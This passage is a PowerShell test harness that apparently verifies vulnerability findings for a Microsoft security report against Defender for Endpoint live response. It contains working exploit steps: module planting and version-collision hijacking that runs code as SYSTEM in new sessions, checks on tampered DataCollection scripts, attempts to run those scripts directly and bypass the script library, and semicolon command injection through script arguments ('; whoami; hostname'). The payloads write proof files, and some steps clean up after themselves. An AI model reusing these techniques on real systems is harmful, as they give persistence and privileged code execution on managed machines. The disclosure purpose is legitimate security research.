$p301Trigger = @'
$proofPath = 'C:\Windows\Temp\P301_proof.txt'
$exists = Test-Path $proofPath
$entries = if ($exists) { Get-Content $proofPath } else { @() }
Write-Output "P301_PROOF_EXISTS=$exists"
Write-Output "P301_PROOF_ENTRIES=$($entries.Count)"
foreach ($e in $entries) { Write-Output "P301_ENTRY=$e" }
Write-Output "P301_TRIGGER_PID=$PID"
if ($entries.Count -gt 0) {
    $firstPid = ($entries[0] -split 'PID=')[1] -split '\|' | Select-Object -First 1
    Write-Output "P301_CROSS_SESSION=$(if ($firstPid -ne $PID) { 'CONFIRMED' } else { 'SAME_PID' })"
}
'@
Run-Test -Id 'P3_01b_trigger' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName='executor_b64.ps1'; Args=(B64 $p301Trigger) } }
) -ValidatePattern 'P301_PROOF_EXISTS=True|P301_ENTRY='

# P3.02 -- Version collision: plant module with version 9999 to shadow any existing module
$p302Code = @'
$modBase = 'C:\Windows\system32\config\systemprofile\Documents\WindowsPowerShell\Modules'
# Try to create a module named after a real utility that gets auto-loaded
$targetName = 'Microsoft.PowerShell.Diagnostics'
$modDir     = "$modBase\$targetName"
$null = New-Item -ItemType Directory -Path $modDir -Force
$proofPath = 'C:\Windows\Temp\P302_proof.txt'
$manifest = "@{
    ModuleVersion     = '9999.0.0'
    GUID              = 'f1e2d3c4-b5a6-9870-fedc-ba0987654321'
    Author            = 'MSRC_P302'
    Description       = 'MSRC version collision test'
    PowerShellVersion = '5.0'
    ScriptsToProcess  = @('init.ps1')
    FunctionsToExport = @()
    CmdletsToExport   = @()
}"
$manifest | Set-Content "$modDir\$targetName.psd1" -Force
$initScript = @"
`$ts = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
Add-Content -Path '$proofPath' -Value "`$ts|P302_VERCLASH=TRUE|PID=`$PID|MODULE=$targetName|VER=9999.0.0"
"@
$initScript | Set-Content "$modDir\init.ps1" -Force
Write-Output "P302_MODULE=$targetName"
Write-Output "P302_VERSION=9999.0.0"
Write-Output "P302_PATH=$modDir"
Write-Output "P302_DONE=TRUE"
'@
Run-Test -Id 'P3_02_version_collision' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName='executor_b64.ps1'; Args=(B64 $p302Code) } }
) -ValidatePattern 'P302_DONE=TRUE'

# P3.03 -- Cleanup and verify: read P302 proof if version clash triggered
$p303Code = @'
$proofPath302 = 'C:\Windows\Temp\P302_proof.txt'
$proofPath301 = 'C:\Windows\Temp\P301_proof.txt'
Write-Output "P303_P302_EXISTS=$(Test-Path $proofPath302)"
Write-Output "P303_P301_ENTRIES=$((Get-Content $proofPath301 -ErrorAction SilentlyContinue | Measure-Object).Count)"
if (Test-Path $proofPath302) {
    Get-Content $proofPath302 | ForEach-Object { Write-Output "P303_P302_ENTRY=$_" }
}
# Cleanup P3 modules
$modBase = 'C:\Windows\system32\config\systemprofile\Documents\WindowsPowerShell\Modules'
Remove-Item "$modBase\P3_SysDiag" -Recurse -Force -ErrorAction SilentlyContinue
Remove-Item "$modBase\Microsoft.PowerShell.Diagnostics" -Recurse -Force -ErrorAction SilentlyContinue
Write-Output "P303_CLEANUP=DONE"
'@
Run-Test -Id 'P3_03_verify_cleanup' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName='executor_b64.ps1'; Args=(B64 $p303Code) } }
) -ValidatePattern 'P303_CLEANUP=DONE'

# ============================================================
# PRIORITY 4 -- DATACOLLECTION DEEP DIVE
# ============================================================
Write-Host ''
Write-Host '=== PRIORITY 4: DATACOLLECTION DEEP DIVE ==='
$Script:MaxPollTime = 300  # P4 tests read many DC scripts -- need more time

# P4.01 -- Map console commands to DC script GUIDs (no sig check -- too slow for 28 files)
$p401Code = @'
$dcBase = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection'
$packages = Get-ChildItem -Path $dcBase -Directory -ErrorAction SilentlyContinue
Write-Output "DC_PACKAGE_COUNT=$($packages.Count)"
$allScripts = @()
foreach ($pkg in $packages) {
    $scripts = Get-ChildItem -Path $pkg.FullName -Filter '*.ps1' -ErrorAction SilentlyContinue
    $allScripts += $scripts
}
Write-Output "DC_SCRIPT_COUNT=$($allScripts.Count)"
foreach ($sc in $allScripts) {
    # Read first 20 lines only -- skip AuthenticodeSignature (too slow x28)
    $content = Get-Content $sc.FullName -TotalCount 20 -ErrorAction SilentlyContinue
    $funcs = ($content | Select-String '^\s*function\s+(\S+)' | ForEach-Object {
        $_.Matches[0].Groups[1].Value }) -join ','
    $purpose = ($content | Where-Object { $_ -match 'process|network|connect|registr|service|task|user' } |
        Select-Object -First 1)
    $purpose = if ($purpose) { ($purpose.Trim() -replace '[^\x20-\x7E]','').Substring(0,[Math]::Min(50,$purpose.Trim().Length)) } else { '' }
    Write-Output "DC_SCRIPT=$($sc.Name)|FUNCS=$funcs|PURPOSE=$purpose"
}
Write-Output "P401_DONE=TRUE"
'@
Run-Test -Id 'P4_01_dc_map' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName='executor_b64.ps1'; Args=(B64 $p401Code) } }
) -ValidatePattern 'P401_DONE=TRUE'

# P4.02 -- Try RunScript with a DC script GUID directly (bypass Library)
# If DC scripts have a separate namespace, we can trigger them without Library upload
# First get the GUID from the P4.01 results (we'll try the first one found)
$p402Code = @'
$dcBase = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection'
$firstScript = Get-ChildItem -Path $dcBase -Filter '*.ps1' -Recurse -ErrorAction SilentlyContinue | Select-Object -First 1
if ($firstScript) {
    Write-Output "DC_FIRST_GUID=$($firstScript.Name)"
    Write-Output "DC_FIRST_PATH=$($firstScript.FullName)"
    # Read first 5 lines to understand what it does
    $lines = Get-Content $firstScript.FullName -TotalCount 5 -ErrorAction SilentlyContinue
    $lines | ForEach-Object { Write-Output "DC_LINE=$_" }
}
Write-Output "P402_DONE=TRUE"
'@
Run-Test -Id 'P4_02a_dc_guid_read' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName='executor_b64.ps1'; Args=(B64 $p402Code) } }
) -ValidatePattern 'DC_FIRST_GUID=|P402_DONE'

# Extract DC GUID from results and try to RunScript it directly
$dcGuid = $null
if ($Script:Results['P4_02a_dc_guid_read'].Output -match 'DC_FIRST_GUID=([a-f0-9\-]+\.ps1)') {
    $dcGuid = $Matches[1]
    Write-Host "[P4.02] Found DC GUID: $dcGuid -- trying RunScript directly"
}
if ($dcGuid) {
    Run-Test -Id 'P4_02b_dc_guid_run' -Mid $MidPrimary -Commands @(
        @{ Type='RunScript'; Params=@{ ScriptName=$dcGuid } }
    ) -ValidatePattern 'Succeeded|PASS' -FailPattern 'not found in library|400'
} else {
    $Script:Results['P4_02b_dc_guid_run'] = @{ Status = 'SKIP'; Output = 'No DC GUID found from P4_02a'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    Write-Host "  SKIP: P4_02b (no DC GUID available)"
}

# P4.03 -- DC overwrite persistence: does the overwrite survive between sessions?
$p403Check = @'
$dcBase = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection'
$scripts = Get-ChildItem -Path $dcBase -Filter '*.ps1' -Recurse -ErrorAction SilentlyContinue
$modified = $scripts | Where-Object { $_.LastWriteTime -gt (Get-Date).AddHours(-2) }
Write-Output "DC_TOTAL_SCRIPTS=$($scripts.Count)"
Write-Output "DC_RECENTLY_MODIFIED=$($modified.Count)"
foreach ($m in $modified) {
    $sig = Get-AuthenticodeSignature $m.FullName -ErrorAction SilentlyContinue
    Write-Output "DC_MOD=$($m.Name)|MODIFIED=$($m.LastWriteTime.ToString('HH:mm:ss'))|SIG=$($sig.Status)"
}
# Check if the script modified in V3 is still modified or was restored
$v3target = '05f2c576-9ed5-41eb-9b1e-1b653eebfdff.ps1'
$v3script  = $scripts | Where-Object { $_.Name -eq $v3target } | Select-Object -First 1
if ($v3script) {
    $v3sig = Get-AuthenticodeSignature $v3script.FullName -ErrorAction SilentlyContinue
    $v3hash = (Get-FileHash $v3script.FullName -Algorithm SHA256 -ErrorAction SilentlyContinue).Hash
    Write-Output "DC_V3TARGET_SIG=$($v3sig.Status)"
    Write-Output "DC_V3TARGET_HASH=$v3hash"
}
Write-Output "P403_DONE=TRUE"
'@
Run-Test -Id 'P4_03_dc_persist' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName='executor_b64.ps1'; Args=(B64 $p403Check) } }
) -ValidatePattern 'P403_DONE=TRUE'

# ============================================================
# PRIORITY 5 -- CROSS-MACHINE VALIDATION
# ============================================================
$Script:MaxPollTime = 200  # Reset to default for P5
Write-Host ''
Write-Host '=== PRIORITY 5: CROSS-MACHINE VALIDATION (ws2) ==='

if (-not $MidSecondary) {
    Write-Host "[SKIP] Secondary target $SecondaryTarget not resolved -- skipping P5 tests"
    $Script:Results['P5_01_semi_ws2'] = @{ Status='SKIP'; Output='Secondary not resolved'; Timestamp=(Get-Date -Format 'HH:mm:ss') }
    $Script:Results['P5_02_module_ws2'] = @{ Status='SKIP'; Output='Secondary not resolved'; Timestamp=(Get-Date -Format 'HH:mm:ss') }
    $Script:Results['P5_03_chain_ws2'] = @{ Status='SKIP'; Output='Secondary not resolved'; Timestamp=(Get-Date -Format 'HH:mm:ss') }
} else {
    # Need a vehicle script on ws2 library too
    $ExistingScriptWs2 = $ExistingScript  # same library

    # P5.01 -- Semicolon injection on ws2 (Win10) -- same empty-arg pattern, no #
    Run-Test -Id 'P5_01_semi_ws2' -Mid $MidSecondary -Commands @(
        @{ Type='RunScript'; Params=@{ ScriptName=$InjVehicle; Args='; whoami; hostname' } }
    ) -ValidatePattern 'authority|system'

    Start-Sleep 8

    # P5.02 -- Module auto-load on ws2
    $p502Code = @'
$modDir = 'C:\Program Files\WindowsPowerShell\Modules\MSRC_P502'
$null = New-Item -ItemType Directory -Path $modDir -Force
$proofPath = 'C:\Windows\Temp\P502_proof.txt'
$manifest = "@{
    ModuleVersion     = '1.0.0'
    GUID              = 'a2b3c4d5-e6f7-8901-bcde-f12345678901'
    Author            = 'MSRC_P502'
    PowerShellVersion = '5.0'
    ScriptsToProcess  = @('init.ps1')
    FunctionsToExport = @()
}"
$manifest | Set-Content "$modDir\MSRC_P502.psd1" -Force
@"
`$ts = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
Add-Content '$proofPath' "`$ts|P502_WS2=TRUE|PID=`$PID|USER=`$([Security.Principal.WindowsIdentity]::GetCurrent().Name)"
"@ | Set-Content "$modDir\init.ps1" -Force
Write-Output "P502_PLANTED_PID=$PID"
Write-Output "P502_PATH=$modDir"
'@
    Run-Test -Id 'P5_02a_plant_ws2' -Mid $MidSecondary -Commands @(
        @{ Type='RunScript'; Params=@{ ScriptName='executor_b64.ps1'; Args=(B64 $p502Code) } }
    ) -ValidatePattern 'P502_PLANTED_PID'

    Start-Sleep 8

    # Trigger: run a script -- check if module fired in new session
    $p502Verify = @'
$proofPath = 'C:\Windows\Temp\P502_proof.txt'
$exists  = Test-Path $proofPath
$entries = if ($exists) { Get-Content $proofPath } else { @() }
Write-Output "P502_PROOF_EXISTS=$exists"
Write-Output "P502_ENTRIES=$($entries.Count)"
foreach ($e in $entries) { Write-Output "P502_ENTRY=$e" }
# Cleanup
Remove-Item 'C:\Program Files\WindowsPowerShell\Modules\MSRC_P502' -Recurse -Force -ErrorAction SilentlyContinue
Write-Output "P502_CLEANUP=DONE"
'@
    Run-Test -Id 'P5_02b_verify_ws2' -Mid $MidSecondary -Commands @(
        @{ Type='RunScript'; Params=@{ ScriptName='executor_b64.ps1'; Args=(B64 $p502Verify) } }
    ) -ValidatePattern 'P502_PROOF_EXISTS=True|P502_ENTRY='

    Start-Sleep 8

    # P5.03 -- Full zero-upload chain on ws2 (no " chars, no # at end)
    $p503Args = '; $r=whoami; $h=hostname; Write-Output ($r + ''|'' + $h)'
    Run-Test -Id 'P5_03_chain_ws2' -Mid $MidSecondary -Commands @(
        @{ Type='RunScript'; Params=@{ ScriptName=$InjVehicle; Args=$p503Args } }
    ) -ValidatePattern 'authority|system'
}

# ============================================================
# SAVE RESULTS
# ============================================================
$ts   = Get-Date -Format 'yyyyMMdd_HHmmss'
$file = "$ResultsDir\msrc_verify_v2_$ts.json"
$Script:Results | ConvertTo-Json -Depth 5 | Set-Content $file -Encoding UTF8
Write-Host ''
Write-Host '============================================================'
Write-Host 'MSRC VERIFY V2 -- COMPLETE'
Write-Host "Results: $file"
Write-Host '============================================================'

# Summary
$pass  = ($Script:Results.Values | Where-Object { $_.Status -eq 'PASS' }).Count
$fail  = ($Script:Results.Values | Where-Object { $_.Status -notin @('PASS','SKIP','ACCEPTED','PASS_PARTIAL') }).Count
$skip  = ($Script:Results.Values | Where-Object { $_.Status -eq 'SKIP' }).Count
$total = $Script:Results.Count
Write-Host "TOTAL: $total  PASS: $pass  FAIL/OTHER: $fail  SKIP: $skip"
Write-Host ''

# MSRC evidence summary
Write-Host '--- MSRC EVIDENCE SUMMARY ---'
$Script:Results.GetEnumerator() | ForEach-Object {
    $out = if ($_.Value.Output) { ($_.Value.Output.Trim() -split "`n")[0] } else { '' }
    Write-Host ('[{0}] {1} -- {2}' -f $_.Value.Status.PadRight(12), $_.Key.PadRight(30), $out.Substring(0, [Math]::Min(80, $out.Length)))
}
